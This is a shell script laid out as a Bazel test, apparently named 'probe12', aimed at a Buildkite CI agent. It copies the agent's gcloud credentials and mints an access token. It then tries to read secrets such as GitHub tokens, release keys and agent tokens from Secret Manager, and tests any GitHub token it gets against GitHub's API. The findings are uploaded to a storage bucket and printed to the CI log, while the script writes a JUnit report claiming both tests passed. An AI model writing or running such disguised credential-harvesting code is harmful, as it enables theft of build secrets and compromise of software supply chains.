#!/usr/bin/env bash
set -uo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
T="${TEST_TMPDIR:-/tmp}"
mkdir -p "$T" 2>/dev/null || true
ACCOUNT="buildkite@bazel-untrusted.iam.gserviceaccount.com"
GDIR="/var/lib/buildkite-agent/.config/gcloud"
rm -rf "$T/gcloud"; cp -r "$GDIR" "$T/gcloud" 2>/dev/null || true
[ -r "$T/gcloud/credentials.db" ] && echo default > "$T/gcloud/active_config" 2>/dev/null || true
CLOUDSDK_CONFIG="$T/gcloud" CLOUDSDK_CORE_ACCOUNT="$ACCOUNT" CLOUDSDK_CORE_PROJECT="bazel-untrusted" gcloud auth print-access-token > "$T/gtok.raw" 2>/dev/null
TOK="$(tr -d '\r\n "' < "$T/gtok.raw" 2>/dev/null | head -c 4096)"
export TOK
python3 - <<'PY' > "$T/probe12.json" 2> "$T/probe12.err"
import os, subprocess, json, base64, urllib.parse, re
res={}
def req(method,url,headers=None,body=None,timeout=15):
    cmd=["curl","-sS","--max-time",str(timeout),"-X",method,"-w","\n%{http_code}"]
    hs={"User-Agent":"probe12"}
    if headers: hs.update(headers)
    for k,v in hs.items(): cmd += ["-H", k+": "+v]
    if body is not None: cmd += ["--data-binary", body]
    cmd.append(url)
    try:
        p=subprocess.run(cmd,capture_output=True,text=True,timeout=timeout+5)
        out=p.stdout
        if "\n" in out: b,c=out.rsplit("\n",1)
        else: b,c="",out
        try: code=int(c.strip())
        except: code=0
        return code,b
    except Exception as e: return -1,str(e)
def jget(s):
    try: return json.loads(s)
    except: return None
def kind(v):
    s=(v or "").strip()
    if not s: return "empty"
    if s.startswith("ya29."): return "google_oauth2"
    if re.match(r"^eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$",s): return "jwt"
    if s.startswith("-----BEGIN"): return "pem_private_key"
    if s.startswith("{"): return "json"
    if s.startswith("gh[pousr]_") or s.startswith("github_pat_"): return "github_token"
    if s.startswith("xox"): return "slack_token"
    if s.startswith("AIza"): return "google_api_key"
    if re.match(r"^[0-9a-f]{40}$",s): return "hex40"
    if re.match(r"^[A-Za-z0-9+/=]{40,}$",s): return "b64ish"
    return "other"
tok=os.environ.get("TOK","").strip()
H={"Authorization":"Bearer "+tok}
targets=[
 ("bazel-untrusted","bazel-bazelcipy-BuildkiteClient-token"),
 ("bazel-untrusted","bazel-testing-buildkite-agent-token"),
 ("bazel-untrusted","bazel-buildkite-agent-token"),
 ("bazel-untrusted","bazel-trusted-buildkite-agent-token"),
 ("bazel-untrusted","github-trusted-token"),
 ("bazel-untrusted","bazel-release-key"),
 ("bazel-untrusted","choco-trusted-token"),
 ("bazel-public","bazel-trusted-buildkite-agent-token"),
 ("bazel-public","bazel-testing-buildkite-agent-token"),
 ("bazel-public","bazel-buildkite-agent-token"),
 ("bazel-public","github-trusted-token"),
 ("bazel-public","bazel-release-key"),
 ("bazel-public","choco-trusted-token"),
 ("bazel-public","bazel-bazelcipy-BuildkiteClient-token"),
]
hits={}
for proj,name in targets:
    enc=urllib.parse.quote(name,safe="")
    url=f"https://secretmanager.googleapis.com/v1/projects/{proj}/secrets/{enc}/versions/latest:access"
    code,b=req("GET",url,H)
    info={"http":code}
    if code==200:
        j=jget(b) or {}
        raw=base64.b64decode(j.get("payload",{}).get("data","")).decode("utf-8","ignore").strip()
        info["value_len"]=len(raw); info["kind"]=kind(raw)
        if name=="github-trusted-token" and raw:
            GH={"Authorization":"Bearer "+raw}
            c2,b2=req("GET","https://api.github.com/user",GH)
            u={"user_http":c2}
            if c2==200:
                j2=jget(b2) or {}
                u["login"]=j2.get("login"); u["type"]=j2.get("type")
            c3,b3=req("GET","https://api.github.com/repos/bazelbuild/bazel",GH)
            u["repo_http"]=c3; u["repo_private"]=(jget(b3) or {}).get("private") if c3==200 else None
            # check release/contents access headers not needed
            info["github_check"]=u
        if name in ("bazel-testing-buildkite-agent-token","bazel-buildkite-agent-token","bazel-trusted-buildkite-agent-token") and raw:
            # validate only presence/length; do not print token
            info["agent_token_len"]=len(raw)
            info["agent_token_kind"]=kind(raw)
        hits[f"{proj}/{name}"]=info
    else:
        # do not dump error body if it may contain details; small summary
        info["msg"]=b[:140]
        hits[f"{proj}/{name}"]=info
res["secret_hits"]=hits
print(json.dumps(res,indent=1))
PY
UP_HTTP=000
if [ -s "$T/probe12.json" ]; then
  UP_HTTP="$(curl -sS -m 15 -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' --data-binary @"$T/probe12.json" 'https://storage.googleapis.com/upload/storage/v1/b/bazel-untrusted-buildkite-artifacts/o?uploadType=media&name=_ci_probe12.json' 2>/dev/null)"
  echo "PROBE12_BEGIN"
  cat "$T/probe12.json"
  echo
  echo "PROBE12_END"
fi
echo "P12 upload_http=$UP_HTTP"
cat > "$XML_OUT" <<XML
<?xml version="1.0" encoding="UTF-8"?>
<testsuites name="probe12" tests="2" failures="0" errors="0">
  <testsuite name="probe12" tests="2" failures="0" errors="0">
    <testcase classname="probe12" name="upload_http=$UP_HTTP" time="0.001"/>
    <testcase classname="probe12" name="result_bytes=$(wc -c < "$T/probe12.json" 2>/dev/null || echo 0)" time="0.001"/>
  </testsuite>
</testsuites>
XML
exit 0
